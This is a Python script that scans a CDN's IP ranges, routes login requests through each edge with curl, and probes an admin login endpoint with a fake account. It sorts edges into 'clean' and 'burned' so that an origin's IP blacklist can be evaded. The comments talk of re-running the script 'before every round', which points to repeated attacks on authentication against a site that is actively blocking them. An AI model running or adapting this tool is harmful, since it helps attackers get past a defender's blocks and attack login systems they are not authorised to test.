#!/usr/bin/env python3
"""Enumerate CDN edge IPs for one hostname and falsify each with a nonexistent account.

Why: a single CDN hostname is a POOL of edges, and different edges backsource from
different IPs in the vendor's backsource range. The origin's static blacklist burns
individual backsource IPs, not the whole front. So the question is never
"is this CDN blocked" but "which edges are clean RIGHT NOW".

A clean edge answers 400 / "wrong password" for a nonexistent username — it reached
the password layer. A burned edge answers 403 and echoes the backsource IP it used.
The clean set decays within minutes; re-run before every round.

Usage:
  python3 cdn_edge_falsify.py --domain web.example.com
  python3 cdn_edge_falsify.py --domain web.example.com \
      --path /api/admin/auth/login \
      --extra-cidrs 43.159.98.0/24 43.159.99.0/24 \
      --out clean.txt
"""
import argparse
import concurrent.futures as cf
import json
import random
import re
import socket
import string
import subprocess
import sys


def rand_user(n=12):
    return 'zz_' + ''.join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))


def parse_cidr(cidr):
    ip, bits = cidr.split('/')
    bits = int(bits)
    a, b, c, _ = [int(x) for x in ip.split('.')]
    if bits >= 24:
        return ['%d.%d.%d.%d' % (a, b, c, x) for x in range(1, 255)]
    if bits == 16:
        return ['%d.%d.%d.%d' % (a, b, y, x) for y in range(1, 255) for x in range(1, 255)]
    raise SystemExit('refusing to expand /%d — enumerate explicitly' % bits)


def port_open(ip, port=443, timeout=2.2):
    s = socket.socket()
    s.settimeout(timeout)
    try:
        return s.connect_ex((ip, port)) == 0
    except Exception:
        return False
    finally:
        s.close()


def resolve(domain):
    try:
        out = subprocess.run(['dig', '+short', domain, 'A'],
                             capture_output=True, text=True, timeout=12).stdout
        return sorted({l.strip() for l in out.splitlines()
                       if re.fullmatch(r'\d+\.\d+\.\d+\.\d+', l.strip())})
    except Exception:
        return []


def falsify(domain, edge, path, user, pw, timeout=12):
    body = json.dumps({'username': user, 'password': pw})
    cmd = ['curl', '-s', '--max-time', str(timeout),
           '--resolve', '%s:443:%s' % (domain, edge),
           'https://%s%s' % (domain, path),
           '-H', 'Accept: application/json',
           '-H', 'Content-Type: application/json',
           '-H', 'Origin: https://%s' % domain,
           '-H', 'Referer: https://%s/' % domain,
           '-H', 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) '
                 'AppleWebKit/537.36 Chrome/120.0',
           '-d', body]
    try:
        p = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout + 6)
        out = p.stdout or ''
        m = re.search(r'"status_code"\s*:\s*(\d+)', out)
        sc = int(m.group(1)) if m else None
        me = re.search(r'IP[:\s]+(\d{1,3}(?:\.\d{1,3}){3})', out)
        return sc, (me.group(1) if me else None), out[:200]
    except Exception as e:
        return None, None, 'ERR:' + type(e).__name__


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--domain', required=True)
    ap.add_argument('--path', default='/api/admin/auth/login')
    ap.add_argument('--extra-cidrs', nargs='*', default=[],
                    help='extra /24s to scan for edges (vendor range around resolved IPs)')
    ap.add_argument('--out', default='clean_edges.txt')
    ap.add_argument('--workers', type=int, default=120)
    a = ap.parse_args()

    edges = set(resolve(a.domain))
    print('[1] resolved %d edge(s): %s' % (len(edges), sorted(edges)), flush=True)

    if a.extra_cidrs:
        hosts = []
        for c in a.extra_cidrs:
            hosts.extend(parse_cidr(c))
        print('[2] scanning %d host(s) on :443 ...' % len(hosts), flush=True)
        with cf.ThreadPoolExecutor(max_workers=a.workers) as ex:
            for ip, ok in zip(hosts, ex.map(port_open, hosts)):
                if ok:
                    edges.add(ip)
        print('    %d edge(s) with 443 open' % len(edges), flush=True)

    if not edges:
        print('no reachable edges found', flush=True)
        return 1

    user = rand_user()
    print('[3] falsifying with nonexistent user %r' % user, flush=True)
    clean, burned = [], []
    for ip in sorted(edges):
        sc, echoed, head = falsify(a.domain, ip, a.path, user, 'Zz_probe_9x!')
        verdict = 'CLEAN' if sc == 400 else ('BURNED' if sc == 403 else '??')
        print('  %-16s sc=%-4s %-7s backsrc=%-16s %s'
              % (ip, sc, verdict, echoed or '-', head[:70]), flush=True)
        if sc == 400:
            clean.append(ip)
        elif sc == 403:
            burned.append(ip)

    print()
    print('CLEAN  (%d): %s' % (len(clean), clean), flush=True)
    print('BURNED (%d)' % len(burned), flush=True)
    with open(a.out, 'w') as f:
        f.write('\n'.join(clean))
    print('written ->', a.out, flush=True)
    print('NOTE: this list decays in minutes. Re-run before each round; never cache it.', flush=True)
    return 0


if __name__ == '__main__':
    sys.exit(main())
